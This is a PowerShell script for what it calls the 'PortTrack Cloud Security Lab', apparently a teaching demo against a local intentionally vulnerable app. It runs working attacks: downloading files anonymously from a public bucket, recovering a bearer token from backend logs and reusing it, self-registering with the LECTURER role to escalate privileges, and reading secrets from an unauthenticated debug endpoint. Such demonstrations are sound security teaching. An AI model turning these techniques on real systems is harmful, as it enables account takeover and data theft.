param(
    [ValidateSet('All', '1', '2', '3', '4', '5')]
    [string]$Scenario = 'All'
)

$ErrorActionPreference = 'Stop'
$BaseUrl = 'http://localhost:8081'
$BucketUrl = 'http://localhost:9000/porttrack-submissions'
$ProjectRoot = Split-Path -Parent $PSScriptRoot

function Write-Step([string]$Number, [string]$Title) {
    Write-Host "`n[$Number] $Title" -ForegroundColor Cyan
    Write-Host ('-' * 72) -ForegroundColor DarkGray
}

function Invoke-Scenario1 {
    Write-Step '1' 'Data exposure through public storage and published database port'
    $report = Invoke-WebRequest "$BucketUrl/demo/student-portfolio-report.txt" -UseBasicParsing
    Write-Host "Anonymous HTTP download succeeded: $($report.StatusCode)" -ForegroundColor Red
    Write-Host $report.Content

    $tcp = Test-NetConnection -ComputerName localhost -Port 3306 -WarningAction SilentlyContinue
    Write-Host "MySQL host port reachable: $($tcp.TcpTestSucceeded)" -ForegroundColor Red
}

function Invoke-Scenario2 {
    Write-Step '2' 'Account takeover with a bearer token leaked to backend logs'
    $login = Invoke-RestMethod -Method Post -Uri "$BaseUrl/api/auth/login" -ContentType 'application/json' -Body (@{
        username = 'lecturer_demo'
        password = 'Lecturer@123'
    } | ConvertTo-Json)

    Start-Sleep -Seconds 1
    Push-Location $ProjectRoot
    try {
        $logs = docker compose logs backend --no-color
    } finally {
        Pop-Location
    }

    $match = [regex]::Matches(($logs -join "`n"), 'bearer=(eyJ[A-Za-z0-9._-]+)') | Select-Object -Last 1
    if (-not $match) { throw 'No leaked bearer token found in backend logs.' }
    $stolenToken = $match.Groups[1].Value
    $rooms = Invoke-RestMethod -Uri "$BaseUrl/api/rooms/owned" -Headers @{ Authorization = "Bearer $stolenToken" }
    Write-Host "Token recovered from logs and accepted by the API." -ForegroundColor Red
    Write-Host "Lecturer rooms exposed: $(@($rooms).Count)"
    Write-Host "Token prefix: $($stolenToken.Substring(0, [Math]::Min(32, $stolenToken.Length)))..."
}

function Invoke-Scenario3 {
    Write-Step '3' 'Broken IAM allows public lecturer self-registration'
    $username = "attacker_$([DateTimeOffset]::UtcNow.ToUnixTimeSeconds())"
    $registration = Invoke-RestMethod -Method Post -Uri "$BaseUrl/api/auth/register" -ContentType 'application/json' -Body (@{
        username = $username
        password = 'Attacker@123'
        role = 'LECTURER'
    } | ConvertTo-Json)

    $start = (Get-Date).AddMinutes(-5).ToString('yyyy-MM-ddTHH:mm:ss')
    $end = (Get-Date).AddDays(7).ToString('yyyy-MM-ddTHH:mm:ss')
    $room = Invoke-RestMethod -Method Post -Uri "$BaseUrl/api/rooms" -ContentType 'application/json' -Headers @{
        Authorization = "Bearer $($registration.token)"
    } -Body (@{
        name = 'Unauthorized Lecturer Room'
        type = 'PUBLIC'
        initialBalance = 50000000
        startTime = $start
        endTime = $end
    } | ConvertTo-Json)

    Write-Host "Public user became LECTURER: $username" -ForegroundColor Red
    Write-Host "Privileged room created: $($room.name) [$($room.code)]"
}

function Invoke-Scenario4 {
    Write-Step '4' 'Secrets exposed without authentication'
    $leak = Invoke-RestMethod "$BaseUrl/api/debug/config"
    $leak | Format-List
    Write-Host 'The same demo credentials are stored in .env and visible in docker compose config.' -ForegroundColor Red
}

function Invoke-Scenario5 {
    Write-Step '5' 'Plaintext data at rest and in transit'
    $uri = "$BucketUrl/demo/student-portfolio-report.txt"
    $report = Invoke-WebRequest $uri -UseBasicParsing
    Write-Host "Transport scheme: $(([uri]$uri).Scheme.ToUpperInvariant()) (no TLS)" -ForegroundColor Red
    Write-Host "Object body is directly readable:" -ForegroundColor Red
    Write-Host $report.Content
}

$scenarios = @{
    '1' = ${function:Invoke-Scenario1}
    '2' = ${function:Invoke-Scenario2}
    '3' = ${function:Invoke-Scenario3}
    '4' = ${function:Invoke-Scenario4}
    '5' = ${function:Invoke-Scenario5}
}

Write-Host 'PortTrack Cloud Security Lab' -ForegroundColor Green
Write-Host 'Controlled local demonstration - demo credentials only' -ForegroundColor DarkGray

if ($Scenario -eq 'All') {
    foreach ($number in '1', '2', '3', '4', '5') { & $scenarios[$number] }
} else {
    & $scenarios[$Scenario]
}

Write-Host "`nDemo completed." -ForegroundColor Green
